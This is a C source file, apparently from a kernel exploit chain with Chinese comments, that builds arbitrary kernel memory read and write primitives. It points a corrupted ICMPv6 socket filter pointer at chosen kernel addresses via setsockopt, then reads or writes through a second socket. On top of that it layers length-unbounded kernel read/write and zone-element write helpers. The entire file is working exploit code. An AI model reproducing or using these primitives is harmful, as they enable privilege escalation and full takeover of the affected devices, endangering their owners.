#include "krw.h"

#include <errno.h>
#include <netinet/icmp6.h>
#include <netinet/in.h>
#include <string.h>
#include <sys/socket.h>

/* 全局失败标志的唯一实现处 */
_Atomic int g_krw_dead = 0;
_Atomic int g_krw_last_errno = 0;

bool kwr_reset_fault(void) {
    atomic_store_explicit(&g_krw_last_errno, 0, memory_order_relaxed);
    atomic_store_explicit(&g_krw_dead, 0, memory_order_release);
    return true;
}

int kwr_last_errno(void) {
    return atomic_load_explicit(&g_krw_last_errno, memory_order_relaxed);
}

/*
 * 把目标内核地址写进 rw_socket 的 icmp6filt 指针。
 * 失败返回 false 并置 KRW_FAULT —— 不再 while(1)。
 */
static bool set_target_kaddr(uint64_t where) {
    if (!KRW_ALIVE()) {
        return false;
    }
    memset(g_ctx.control_data, 0, sizeof(g_ctx.control_data));
    memcpy(g_ctx.control_data, &where, sizeof(where));

    int res = setsockopt(g_ctx.control_socket, IPPROTO_ICMPV6, ICMP6_FILTER,
                         g_ctx.control_data, sizeof(g_ctx.control_data));
    if (res != 0) {
        LOG_ERR("set_target_kaddr: setsockopt: %s (%d)", strerror(errno), errno);
        KRW_FAIL(errno);
        return false;
    }
    return true;
}

static bool early_kread_raw(uint64_t where, void* read_buf, uint64_t size) {
    if (!KRW_ALIVE()) {
        return false;
    }
    if (size > EARLY_KRW_LENGTH) {
        LOG_ERR("early_kread size %llu > EARLY_KRW_LENGTH", (unsigned long long)size);
        KRW_FAIL(EINVAL);
        return false;
    }
    if (!set_target_kaddr(where)) {
        return false;
    }
    int res = getsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER,
                         read_buf, (socklen_t*)&size);
    if (res != 0) {
        LOG_ERR("early_kread: getsockopt: %s (%d)", strerror(errno), errno);
        KRW_FAIL(errno);
        return false;
    }
    return true;
}

bool early_kread_checked(uint64_t where, void* read_buf, uint64_t size) {
    return early_kread_raw(where, read_buf, size);
}

bool early_kread64_checked(uint64_t where, uint64_t* out) {
    uint64_t value = 0;
    if (!early_kread_raw(where, &value, sizeof(value))) {
        return false;
    }
    *out = value;
    return true;
}

uint64_t early_kread64(uint64_t where) {
    uint64_t value = 0;
    early_kread_raw(where, &value, sizeof(value));
    return value;
}

static bool early_kwrite32bytes(uint64_t where, void* write_buf) {
    if (!KRW_ALIVE()) {
        return false;
    }
    if (!set_target_kaddr(where)) {
        return false;
    }
    int res = setsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER,
                         write_buf, EARLY_KRW_LENGTH);
    if (res != 0) {
        LOG_ERR("early_kwrite32bytes: setsockopt: %s (%d)", strerror(errno), errno);
        KRW_FAIL(errno);
        return false;
    }
    return true;
}

bool early_kwrite64(uint64_t where, uint64_t what) {
    if (!early_kread_raw(where, g_ctx.early_kwrite64_write_buf, EARLY_KRW_LENGTH)) {
        return false;
    }
    memcpy(g_ctx.early_kwrite64_write_buf, &what, sizeof(what));
    return early_kwrite32bytes(where, g_ctx.early_kwrite64_write_buf);
}

bool kread_length(uint64_t address, void* buffer, uint64_t size) {
    uint64_t remaining = size;
    uint64_t read_offset = 0;

    while (remaining != 0) {
        if (!KRW_ALIVE()) {
            return false;
        }
        uint64_t read_size = (remaining >= EARLY_KRW_LENGTH)
                                 ? EARLY_KRW_LENGTH
                                 : (remaining % EARLY_KRW_LENGTH);
        if (!early_kread_raw(address + read_offset,
                             (uint8_t*)buffer + read_offset, read_size)) {
            return false;
        }
        remaining -= read_size;
        read_offset += read_size;
    }
    return true;
}

bool kwrite_length(uint64_t dst, void* src, uint64_t size) {
    uint64_t remaining = size;
    uint64_t write_offset = 0;

    while (remaining != 0) {
        if (!KRW_ALIVE()) {
            return false;
        }
        uint64_t write_size = (remaining >= EARLY_KRW_LENGTH)
                                  ? EARLY_KRW_LENGTH
                                  : (remaining % EARLY_KRW_LENGTH);

        uint64_t kwrite_dst_addr = dst + write_offset;
        uint8_t* kwrite_src_addr = (uint8_t*)src + write_offset;

        if (write_size != EARLY_KRW_LENGTH) {
            if (!kread_length(kwrite_dst_addr, g_ctx.kwrite_length_buffer,
                              EARLY_KRW_LENGTH)) {
                return false;
            }
        }

        memcpy(g_ctx.kwrite_length_buffer, kwrite_src_addr, write_size);
        if (!early_kwrite32bytes(kwrite_dst_addr, g_ctx.kwrite_length_buffer)) {
            return false;
        }

        remaining -= write_size;
        write_offset += write_size;
    }
    return true;
}

bool kwrite_zone_element(uint64_t dst, void* src, uint64_t len) {
    if (len < CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE) {
        LOG_ERR("kwrite_zone_element supports only size >= 0x20");
        return false;
    }

    uint64_t remaining = len;
    uint64_t write_offset = 0;

    while (remaining != 0) {
        if (!KRW_ALIVE()) {
            return false;
        }
        uint64_t write_size = remaining >= CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE
                                  ? CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE
                                  : (remaining % CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE);
        uint64_t kwrite_dst_addr = dst + write_offset;
        uint8_t* kwrite_src_addr = (uint8_t*)src + write_offset;

        if (write_size != CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE) {
            uint64_t adjust = CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE - write_size;
            kwrite_dst_addr -= adjust;
            kwrite_src_addr -= adjust;
        }

        if (!kwrite_length(kwrite_dst_addr, kwrite_src_addr,
                           CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE)) {
            return false;
        }
        remaining -= write_size;
        write_offset += write_size;
    }

    return true;
}
